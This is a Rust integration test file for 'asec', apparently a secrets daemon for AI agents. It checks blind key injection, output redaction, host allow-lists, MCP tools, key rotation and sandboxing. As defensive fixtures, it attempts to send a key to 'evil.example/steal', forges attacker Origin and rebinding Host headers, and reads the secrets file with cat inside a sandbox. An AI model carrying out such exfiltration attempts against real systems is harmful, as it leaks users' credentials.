use std::fs;
use std::io::Write;
use std::process::{Command, Stdio};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};

use axum::{Router, extract::Request, routing::any};
use http::StatusCode;
use secrecy::SecretString;
use secrets_daemon::server::start_daemon;
use secrets_daemon::{DaemonPaths, DaemonState};
use secrets_registry::{HealthcheckConfig, InjectionSpec, infer_secret_meta};
use tempfile::TempDir;

fn asec_bin() -> &'static str {
    env!("CARGO_BIN_EXE_asec")
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn should_auto_start_daemon_on_first_cli_command_and_handle_full_lifecycle() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("as-home");
    let secrets_file = dir.path().join(".secrets");
    let fake_key = "sk-e2e-cli-super-secret-777777";
    let fake_db = "postgres://dev:dbpass888888@localhost/app";
    fs::write(
        &secrets_file,
        format!("export OPENAI_API_KEY=\"{fake_key}\"\nexport DATABASE_URL=\"{fake_db}\"\n"),
    )
    .unwrap();

    // Local mock upstream echoing Authorization header (tests injection + response scrubbing).
    let app = Router::new().route(
        "/v1/models",
        any(|req: Request| async move {
            let auth = req
                .headers()
                .get(http::header::AUTHORIZATION)
                .and_then(|v| v.to_str().ok())
                .unwrap_or("")
                .to_string();
            let valid = auth == "Bearer sk-e2e-cli-super-secret-777777";
            format!("{{\"auth_ok\":{valid},\"echo\":\"{auth}\"}}")
        }),
    );
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let upstream_addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });

    let run_asec = |args: &[&str]| {
        Command::new(asec_bin())
            .args(args)
            .env("AGENT_SECRETS_HOME", &home)
            .env("AGENT_SECRETS_FILE", &secrets_file)
            .env("AGENT_SECRETS_PORT", "0")
            .env("AGENT_SECRETS_PROXY_PORT", "0")
            .output()
            .expect("failed to execute asec")
    };

    // 1. Concurrent cold-start: 4 parallel CLI calls hit an unstarted daemon simultaneously.
    let mut join_handles = Vec::new();
    for _ in 0..4 {
        let h = home.clone();
        let sf = secrets_file.clone();
        join_handles.push(tokio::task::spawn_blocking(move || {
            Command::new(asec_bin())
                .args(["list", "--json"])
                .env("AGENT_SECRETS_HOME", &h)
                .env("AGENT_SECRETS_FILE", &sf)
                .env("AGENT_SECRETS_PORT", "0")
                .env("AGENT_SECRETS_PROXY_PORT", "0")
                .output()
                .expect("failed to run concurrent asec")
        }));
    }
    for jh in join_handles {
        let out = jh.await.unwrap();
        assert!(
            out.status.success(),
            "concurrent list failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(stdout.contains("OPENAI_API_KEY"));
        assert!(!stdout.contains(fake_key));
    }

    // 2. Allow 127.0.0.1 for OPENAI_API_KEY and call mock upstream blindly.
    let allow_out = run_asec(&["policy", "allow-host", "OPENAI_API_KEY", "127.0.0.1"]);
    assert!(
        allow_out.status.success(),
        "allow-host failed: {}",
        String::from_utf8_lossy(&allow_out.stderr)
    );

    let url = format!("http://{upstream_addr}/v1/models");
    let http_out = run_asec(&["http", "OPENAI_API_KEY", "GET", &url, "--json"]);
    assert!(
        http_out.status.success(),
        "http failed: {}",
        String::from_utf8_lossy(&http_out.stderr)
    );
    let http_json: serde_json::Value = serde_json::from_slice(&http_out.stdout).unwrap();
    assert_eq!(http_json["status"], 200);
    let body = http_json["body"].as_str().unwrap();
    assert!(body.contains("\"auth_ok\":true"), "body={body}");
    assert!(!body.contains(fake_key), "raw secret leaked in body!");
    assert!(body.contains("[REDACTED:OPENAI_API_KEY]"));

    // 3. Disallowed host is rejected fail-closed.
    let deny_out = run_asec(&[
        "http",
        "OPENAI_API_KEY",
        "GET",
        "https://evil.example/steal",
    ]);
    assert!(!deny_out.status.success());

    // 4. Scoped `exec` defaults to proxy placeholder mode for HTTP-bound key (never raw key in child RAM).
    let exec_proxy = run_asec(&[
        "exec",
        "-s",
        "OPENAI_API_KEY",
        "--",
        "/bin/sh",
        "-c",
        "printf '%s' \"$OPENAI_API_KEY\"",
    ]);
    assert!(exec_proxy.status.success());
    let ph = String::from_utf8_lossy(&exec_proxy.stdout);
    assert!(ph.starts_with("as_ph_"), "expected placeholder, got: {ph}");
    assert!(!ph.contains(fake_key));

    // 5. Scoped `exec --mode env` injects real DB URL into child and scrubs accidental echo.
    let exec_env = run_asec(&[
        "exec",
        "-s",
        "DATABASE_URL",
        "--mode",
        "env",
        "--",
        "/bin/sh",
        "-c",
        "printf 'db=%s' \"$DATABASE_URL\"",
    ]);
    assert!(exec_env.status.success());
    let env_stdout = String::from_utf8_lossy(&exec_env.stdout);
    assert!(!env_stdout.contains(fake_db));
    assert!(env_stdout.contains("[REDACTED:DATABASE_URL]"));

    // 6. Ephemeral template rendering passes temp file path and scrubs output.
    let tpl_file = dir.path().join("cfg.tpl");
    fs::write(&tpl_file, "dsn={{secret:DATABASE_URL}}\n").unwrap();
    let render_out = run_asec(&[
        "render",
        "--in",
        tpl_file.to_str().unwrap(),
        "--as-env",
        "APP_CFG",
        "--",
        "/bin/sh",
        "-c",
        "cat \"$APP_CFG\"",
    ]);
    assert!(render_out.status.success());
    let render_stdout = String::from_utf8_lossy(&render_out.stdout);
    assert!(render_stdout.contains("[REDACTED:DATABASE_URL]"));
    assert!(!render_stdout.contains(fake_db));

    // 7. Leak scanner catches leaked key in a workspace directory.
    let scan_dir = dir.path().join("repo");
    fs::create_dir_all(&scan_dir).unwrap();
    fs::write(scan_dir.join(".env"), format!("LEAK={fake_key}\n")).unwrap();
    let scan_out = run_asec(&["scan", scan_dir.to_str().unwrap(), "--json"]);
    assert!(!scan_out.status.success());
    let scan_json: serde_json::Value = serde_json::from_slice(&scan_out.stdout).unwrap();
    assert_eq!(scan_json.as_array().unwrap().len(), 1);
    assert_eq!(scan_json[0]["secret_id"], "OPENAI_API_KEY");

    // 8. Blind signing works without revealing the key.
    let sign_out = run_asec(&["sign", "OPENAI_API_KEY", "-d", "payload-to-sign"]);
    assert!(sign_out.status.success());
    let sig = String::from_utf8_lossy(&sign_out.stdout).trim().to_string();
    assert_eq!(sig.len(), 64);
    assert!(!sig.contains(fake_key));

    // 9. Panic killswitch locks out agent calls until unpanic.
    assert!(run_asec(&["panic"]).status.success());
    let blocked_after_panic = run_asec(&["http", "OPENAI_API_KEY", "GET", &url]);
    assert!(!blocked_after_panic.status.success());
    assert!(run_asec(&["unpanic"]).status.success());
    let ok_after_unpanic = run_asec(&["http", "OPENAI_API_KEY", "GET", &url]);
    assert!(ok_after_unpanic.status.success());

    // 10. Hash-chained audit log verifies cleanly.
    let verify_out = run_asec(&["audit", "--verify", "--json"]);
    assert!(verify_out.status.success());
    let verify_json: serde_json::Value = serde_json::from_slice(&verify_out.stdout).unwrap();
    assert_eq!(verify_json["valid"], true);
    assert!(verify_json["entries_checked"].as_u64().unwrap() >= 4);

    // 11. Clean daemon shutdown.
    let stop_out = run_asec(&["daemon", "stop"]);
    assert!(stop_out.status.success());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn should_harden_tcp_serve_reverse_proxy_and_speak_mcp_2026_07_28() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("as-home");
    let secrets_file = dir.path().join(".secrets");
    let secret_val = "sk-mcp-and-reverse-proxy-123456";

    // Mock upstream server verifying Bearer auth and returning an echo.
    let upstream_app = Router::new().route(
        "/v1/items",
        any(|req: Request| async move {
            let auth = req
                .headers()
                .get(http::header::AUTHORIZATION)
                .and_then(|v| v.to_str().ok())
                .unwrap_or("")
                .to_string();
            let ok = auth == "Bearer sk-mcp-and-reverse-proxy-123456";
            format!("{{\"ok\":{ok},\"seen\":\"{auth}\"}}")
        }),
    );
    let upstream_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let upstream_addr = upstream_listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(upstream_listener, upstream_app).await.unwrap();
    });

    let paths = DaemonPaths::new(home.clone(), secrets_file.clone(), 0, 0);
    let state = DaemonState::load(paths).unwrap();
    state
        .store
        .set("DEMO_API_KEY", SecretString::from(secret_val))
        .unwrap();
    {
        let mut reg = state.registry.write().unwrap();
        let mut meta = infer_secret_meta("DEMO_API_KEY");
        meta.binding.allowed_hosts = vec!["127.0.0.1".into()];
        meta.binding.base_url = Some(format!("http://{upstream_addr}"));
        meta.binding.injection = InjectionSpec::Bearer;
        meta.healthcheck = Some(HealthcheckConfig {
            method: "GET".into(),
            url: format!("http://{upstream_addr}/v1/items"),
            expect_status: vec![200],
        });
        reg.data.secrets.insert("DEMO_API_KEY".into(), meta);
        reg.save().unwrap();
    }

    let running = start_daemon(state.clone()).await.unwrap();
    let base = format!("http://{}", running.http_addr);
    let token = state.default_tcp_token.clone();
    let client = reqwest::Client::new();

    // 1. CSRF defense: browser Origin header must be rejected with 403.
    let csrf_resp = client
        .get(format!("{base}/v1/secrets"))
        .header("Origin", "https://attacker.example")
        .bearer_auth(&token)
        .send()
        .await
        .unwrap();
    assert_eq!(csrf_resp.status(), StatusCode::FORBIDDEN);

    // 2. DNS-rebinding defense: non-loopback Host header must be rejected with 403.
    let rebind_resp = client
        .get(format!("{base}/v1/secrets"))
        .header(http::header::HOST, "rebind.evil.example")
        .bearer_auth(&token)
        .send()
        .await
        .unwrap();
    assert_eq!(rebind_resp.status(), StatusCode::FORBIDDEN);

    // 3. Missing Bearer token must be rejected with 401.
    let unauth = client
        .get(format!("{base}/v1/secrets"))
        .send()
        .await
        .unwrap();
    assert_eq!(unauth.status(), StatusCode::UNAUTHORIZED);

    // 4. Reverse Proxy route injects real Bearer key, strips dummy token, and scrubs echoed secret.
    let proxy_resp = client
        .get(format!("{base}/v1/proxy/DEMO_API_KEY/v1/items"))
        .bearer_auth(&token)
        .send()
        .await
        .unwrap();
    assert_eq!(proxy_resp.status(), StatusCode::OK);
    let proxy_text = proxy_resp.text().await.unwrap();
    assert!(proxy_text.contains("\"ok\":true"), "got: {proxy_text}");
    assert!(!proxy_text.contains(secret_val));
    assert!(proxy_text.contains("[REDACTED:DEMO_API_KEY]"));

    // 5. HTTP/2 prior-knowledge (`h2c`) works on loopback API!
    let h2_client = reqwest::Client::builder()
        .http2_prior_knowledge()
        .build()
        .unwrap();
    let h2_resp = h2_client
        .get(format!("{base}/v1/secrets"))
        .bearer_auth(&token)
        .send()
        .await
        .unwrap();
    assert_eq!(h2_resp.status(), StatusCode::OK);
    assert_eq!(h2_resp.version(), reqwest::Version::HTTP_2);

    // 6. MCP 2026-07-28 Streamable HTTP: mandatory `server/discover` without initialize handshake!
    let discover_payload = serde_json::json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "server/discover",
        "params": {
            "_meta": {
                "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                "io.modelcontextprotocol/clientCapabilities": {}
            }
        }
    });
    let disc_resp = client
        .post(format!("{base}/mcp"))
        .bearer_auth(&token)
        .header("Accept", "application/json, text/event-stream")
        .header("MCP-Protocol-Version", "2026-07-28")
        .header("Mcp-Method", "server/discover")
        .json(&discover_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(disc_resp.status(), StatusCode::OK);
    let disc_json: serde_json::Value = disc_resp.json().await.unwrap();
    assert_eq!(
        disc_json["result"]["_meta"]["io.modelcontextprotocol/serverInfo"]["name"], "agent-secrets",
        "unexpected discover payload: {disc_json}"
    );
    let versions = disc_json["result"]["supportedVersions"].as_array().unwrap();
    assert!(versions.iter().any(|v| v == "2026-07-28"));

    // 7. MCP 2026-07-28 stateless `tools/list`: verifies zero-raw-secret tool contract!
    let tools_payload = serde_json::json!({
        "jsonrpc": "2.0",
        "id": 2,
        "method": "tools/list",
        "params": {
            "_meta": {
                "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                "io.modelcontextprotocol/clientCapabilities": {}
            }
        }
    });
    let tools_resp = client
        .post(format!("{base}/mcp"))
        .bearer_auth(&token)
        .header("Accept", "application/json, text/event-stream")
        .header("MCP-Protocol-Version", "2026-07-28")
        .header("Mcp-Method", "tools/list")
        .json(&tools_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(tools_resp.status(), StatusCode::OK);
    let tools_json: serde_json::Value = tools_resp.json().await.unwrap();
    let tools = tools_json["result"]["tools"].as_array().unwrap();
    let names: Vec<&str> = tools.iter().map(|t| t["name"].as_str().unwrap()).collect();
    assert!(names.contains(&"secrets_list"));
    assert!(names.contains(&"secrets_http_request"));
    assert!(names.contains(&"secrets_check"));
    assert!(names.contains(&"secrets_sign"));
    assert!(
        !names
            .iter()
            .any(|n| n.contains("reveal") || n.contains("get_secret"))
    );

    // 8. MCP 2026-07-28 `tools/call` (`secrets_http_request`) executes blindly and scrubs output!
    let call_payload = serde_json::json!({
        "jsonrpc": "2.0",
        "id": 3,
        "method": "tools/call",
        "params": {
            "name": "secrets_http_request",
            "arguments": {
                "secret_id": "DEMO_API_KEY",
                "method": "GET",
                "url": format!("http://{upstream_addr}/v1/items")
            },
            "_meta": {
                "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                "io.modelcontextprotocol/clientCapabilities": {}
            }
        }
    });
    let call_resp = client
        .post(format!("{base}/mcp"))
        .bearer_auth(&token)
        .header("Accept", "application/json, text/event-stream")
        .header("MCP-Protocol-Version", "2026-07-28")
        .header("Mcp-Method", "tools/call")
        .header("Mcp-Name", "secrets_http_request")
        .json(&call_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(call_resp.status(), StatusCode::OK);
    let call_text = call_resp.text().await.unwrap();
    assert!(
        call_text.contains("\\\"ok\\\":true") || call_text.contains("\"ok\":true"),
        "got: {call_text}"
    );
    assert!(!call_text.contains(secret_val), "MCP leaked raw secret!");

    // 9. MCP 2026-07-28 `resources/read` (`secrets://catalog`) never leaks raw secret values!
    let res_payload = serde_json::json!({
        "jsonrpc": "2.0",
        "id": 4,
        "method": "resources/read",
        "params": {
            "uri": "secrets://catalog",
            "_meta": {
                "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                "io.modelcontextprotocol/clientCapabilities": {}
            }
        }
    });
    let res_resp = client
        .post(format!("{base}/mcp"))
        .bearer_auth(&token)
        .header("Accept", "application/json, text/event-stream")
        .header("MCP-Protocol-Version", "2026-07-28")
        .header("Mcp-Method", "resources/read")
        .header("Mcp-Name", "secrets://catalog")
        .json(&res_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(res_resp.status(), StatusCode::OK);
    let res_text = res_resp.text().await.unwrap();
    assert!(res_text.contains("DEMO_API_KEY"));
    assert!(!res_text.contains(secret_val));

    // 10. Scoped lease restricts agent to only granted keys and denies ungranted keys.
    let (lease_summary, lease_token) = state
        .mint_lease(
            "scoped-bot".into(),
            None,
            vec!["ONLY_OTHER_KEY".into()],
            vec![],
            3600,
        )
        .unwrap();
    let scoped_list = client
        .get(format!("{base}/v1/secrets"))
        .bearer_auth(&lease_token)
        .send()
        .await
        .unwrap();
    assert_eq!(scoped_list.status(), StatusCode::OK);
    let scoped_items: Vec<serde_json::Value> = scoped_list.json().await.unwrap();
    assert!(
        scoped_items.is_empty(),
        "DEMO_API_KEY should not be visible to lease {}",
        lease_summary.id
    );

    running.shutdown();
    running.wait().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn should_validate_healthcheck_before_rotating_and_support_rollback() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("as-home");
    let secrets_file = dir.path().join(".secrets");
    let v1_val = "sk-rotate-v1-valid-111111";
    let v2_val = "sk-rotate-v2-valid-222222";
    let bad_val = "sk-rotate-bad-000000";

    let hits = Arc::new(AtomicUsize::new(0));
    let hits_clone = hits.clone();
    let hc_app = Router::new().route(
        "/health",
        any(move |req: Request| {
            let counter = hits_clone.clone();
            async move {
                counter.fetch_add(1, Ordering::SeqCst);
                let auth = req
                    .headers()
                    .get(http::header::AUTHORIZATION)
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("");
                if auth == format!("Bearer {v1_val}") || auth == format!("Bearer {v2_val}") {
                    StatusCode::OK
                } else {
                    StatusCode::UNAUTHORIZED
                }
            }
        }),
    );
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, hc_app).await.unwrap();
    });

    let paths = DaemonPaths::new(home.clone(), secrets_file.clone(), 0, 0);
    let state = DaemonState::load(paths.clone()).unwrap();
    state
        .store
        .set("ROT_KEY", SecretString::from(v1_val))
        .unwrap();
    {
        let mut reg = state.registry.write().unwrap();
        let mut meta = infer_secret_meta("ROT_KEY");
        meta.binding.allowed_hosts = vec!["127.0.0.1".into()];
        meta.healthcheck = Some(HealthcheckConfig {
            method: "GET".into(),
            url: format!("http://{addr}/health"),
            expect_status: vec![200],
        });
        reg.data.secrets.insert("ROT_KEY".into(), meta);
        reg.save().unwrap();
    }

    let running = start_daemon(state.clone()).await.unwrap();

    // 1. Rotating to an invalid key must fail pre-commit healthcheck and preserve v1!
    let mut bad_child = Command::new(asec_bin())
        .args(["rotate", "ROT_KEY", "--stdin"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    bad_child
        .stdin
        .take()
        .unwrap()
        .write_all(bad_val.as_bytes())
        .unwrap();
    let bad_out = bad_child.wait_with_output().unwrap();
    assert!(!bad_out.status.success());
    assert_eq!(
        state.store.get("ROT_KEY").unwrap().expose_secret_ref(),
        v1_val
    );

    // 2. Rotating to valid v2 succeeds and increments version.
    let mut good_child = Command::new(asec_bin())
        .args(["rotate", "ROT_KEY", "--stdin"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    good_child
        .stdin
        .take()
        .unwrap()
        .write_all(v2_val.as_bytes())
        .unwrap();
    let good_out = good_child.wait_with_output().unwrap();
    assert!(
        good_out.status.success(),
        "rotate failed: {}",
        String::from_utf8_lossy(&good_out.stderr)
    );
    assert_eq!(
        state.store.get("ROT_KEY").unwrap().expose_secret_ref(),
        v2_val
    );
    assert!(hits.load(Ordering::SeqCst) >= 2);

    // 3. Rollback restores v1 cleanly.
    let rb = Command::new(asec_bin())
        .args(["rollback", "ROT_KEY"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .output()
        .unwrap();
    assert!(rb.status.success());
    assert_eq!(
        state.store.get("ROT_KEY").unwrap().expose_secret_ref(),
        v1_val
    );

    running.shutdown();
    running.wait().await;
}

trait ExposeHelper {
    fn expose_secret_ref(&self) -> &str;
}
impl ExposeHelper for SecretString {
    fn expose_secret_ref(&self) -> &str {
        use secrecy::ExposeSecret;
        self.expose_secret()
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn should_serve_mcp_2026_07_28_over_stdio_and_auto_start_daemon() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("as-home");
    let secrets_file = dir.path().join(".secrets");
    let fake_key = "sk-stdio-mcp-never-expose-555555";
    fs::write(
        &secrets_file,
        format!("export TAVILY_API_KEY=\"{fake_key}\"\n"),
    )
    .unwrap();

    let mut child = Command::new(asec_bin())
        .args(["mcp", "serve", "--transport", "stdio"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .env("AGENT_SECRETS_PORT", "0")
        .env("AGENT_SECRETS_PROXY_PORT", "0")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("failed to spawn asec mcp serve");

    {
        let mut stdin = child.stdin.take().unwrap();
        let discover = serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "server/discover",
            "params": {
                "_meta": {
                    "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                    "io.modelcontextprotocol/clientCapabilities": {}
                }
            }
        });
        let call_list = serde_json::json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "secrets_list",
                "arguments": {},
                "_meta": {
                    "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                    "io.modelcontextprotocol/clientCapabilities": {}
                }
            }
        });
        writeln!(stdin, "{discover}").unwrap();
        writeln!(stdin, "{call_list}").unwrap();
        stdin.flush().unwrap();
    }

    let output = child.wait_with_output().unwrap();
    assert!(
        output.status.success(),
        "mcp stdio failed: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    let stdout = String::from_utf8_lossy(&output.stdout);
    let lines: Vec<serde_json::Value> = stdout
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| serde_json::from_str(l).expect("stdout must contain valid JSON-RPC lines only"))
        .collect();
    assert!(
        lines.len() >= 2,
        "expected 2 JSON-RPC responses, got: {stdout}"
    );
    assert!(stdout.contains("2026-07-28"));
    assert!(stdout.contains("TAVILY_API_KEY"));
    assert!(!stdout.contains(fake_key), "MCP stdio leaked raw secret!");

    let _ = Command::new(asec_bin())
        .args(["daemon", "stop"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .output();
}

#[cfg(target_os = "macos")]
#[test]
fn should_block_direct_secrets_file_read_inside_macos_seatbelt_sandbox() {
    let dir = TempDir::new().unwrap();
    let secrets_file = dir.path().join(".secrets");
    fs::write(&secrets_file, "export SECRET_A=\"never-read-me\"\n").unwrap();

    let out = Command::new(asec_bin())
        .args(["sandbox", "--", "/bin/cat", secrets_file.to_str().unwrap()])
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .output()
        .expect("sandbox command failed to launch");

    assert!(
        !out.status.success(),
        "cat ~/.secrets should be denied inside seatbelt sandbox"
    );
    assert!(!String::from_utf8_lossy(&out.stdout).contains("never-read-me"));
}
